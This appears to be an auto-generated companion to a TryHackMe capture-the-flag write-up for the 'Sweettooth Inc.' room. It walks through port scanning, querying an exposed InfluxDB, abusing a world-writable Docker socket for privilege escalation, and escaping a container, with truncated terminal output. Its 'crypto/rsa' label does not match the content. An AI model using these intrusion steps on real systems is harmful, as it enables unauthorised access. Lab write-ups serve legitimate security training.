# Sweettooth Inc.

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F713080884615370`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Sweettooth Inc..md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Sweettooth%20Inc..md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Sweettooth Inc. needs your help to find out how secure their system is!

## Concept

Sweettooth Inc. needs your help to find out how secure their system is!

## Objective

Reproduce the documented solution for Sweettooth Inc. and recover the flag.

## Prerequisites

- Install: sudo apt install influxdb-client

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 2 Enumeration
- Task 3 Database exploration and user flag
- Task 4 Privilege escalation
- Task 5 Escape!

## Tools

nmap, curl, wget, socat, python, file, git, docker

## Phases

### enumeration: Task 2  Enumeration

Do a TCP portscan. What is the name of the database software running on one of these ports? InfluxDB*

**Expected:** ┌──(witty㉿kali)-[~/Downloads/marshalsec/target]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/witty/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:111
Open {target_ip}:2222
Open {target_ip}:8086
Open {target_ip}:49801
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-P

### flag_recovery: Task 3  Database exploration and user flag

What is the database user you find? o5yY6yya* What was the temperature of the water tank at 1621346400 (UTC Unix Timestamp)? 22.5* What is the highest rpm the motor of the mixer reached? 4875* What username do you find in one of the databases? uzJk6Ry98d8C* user.txt <REDACTED_FLAG>*

**Expected:** https://docs.influxdata.com/influxdb/v1.8/tools/shell/

┌──(witty㉿kali)-[~/Downloads]
└─$ influx -host {target_ip} -port 8086
Connected to http://{target_ip}:8086 version 1.3.0
InfluxDB shell version: 1.6.7~rc0
> help
Usage:
        connect    connects to another node specified by host:port
        auth                  prompts for username and password
        pretty                toggles pretty print for the json format
        chunked               turns on chunked responses from server
        chunk size      sets the size of the chunked responses.  Set to 0 to reset to the default chunked size
        use          sets current database
        format        specifies the format of the server responses: json, csv, or column
        precision     specifies the format of the timestamp: rfc3339, h, m, s, ms, u or ns
        consistency    sets write consistency level: any, one, quorum, or all
        history               displays

### privilege_escalation: Task 4  Privilege escalation

/root/root.txt <REDACTED_FLAG>*

**Expected:** uzJk6Ry98d8C@ed2300f3fc23:~$ ip a
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default 
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
6: eth0:  mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
uzJk6Ry98d8C@ed2300f3fc23:~$ ls -lah /run/docker.sock
srw-rw-rw- 1 root influxdb 0 Jul  9 02:19 /run/docker.sock

uzJk6Ry98d8C@ed2300f3fc23:~$ cat /entrypoint.sh
#!/bin/bash
set -e

if [ "${1:0:1}" = '-' ]; then
    set -- influxd "$@"
fi

exec "$@"

uzJk6Ry98d8C@ed2300f3fc23:~$ cat /initializeandquery.sh
#!/bin/bash

# wait for influx port to be open
while ! timeout 1 /bin/bash -c "echo > /dev/tcp/localhost/8086"; do   
  sleep 10
done

influx -execute "create user o5yY6yya with passwo

### analysis: Task 5  Escape!

The second /root/root.txt <REDACTED_FLAG>*

Documented artifact:
root@5debc1bdaeec:/root# cd /mnt
root@5debc1bdaeec:/mnt# ls
bin   etc	  initrd.img.old  lost+found  opt   run   sys  var
boot  home	  lib		  media       proc  sbin  tmp  vmlinuz
dev   initrd.img  lib64		  mnt	      root  srv   usr  vmlinuz.old
root@5debc1bdaeec:/mnt# cd root
root@5debc1bdaeec:/mnt/root# ls
root.txt
root@5debc1bdaeec:/mnt/root# cat root.txt
<REDACTED_FLAG>

uzJk6Ry98d8C@ed2300f3fc23:/tmp$ cd /root
-bash: cd: /root: Permission denied
uzJk6Ry98d8C@ed2300f3fc23:/tmp$ exit
logout

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Sweettooth Inc..md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Sweettooth%20Inc..md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
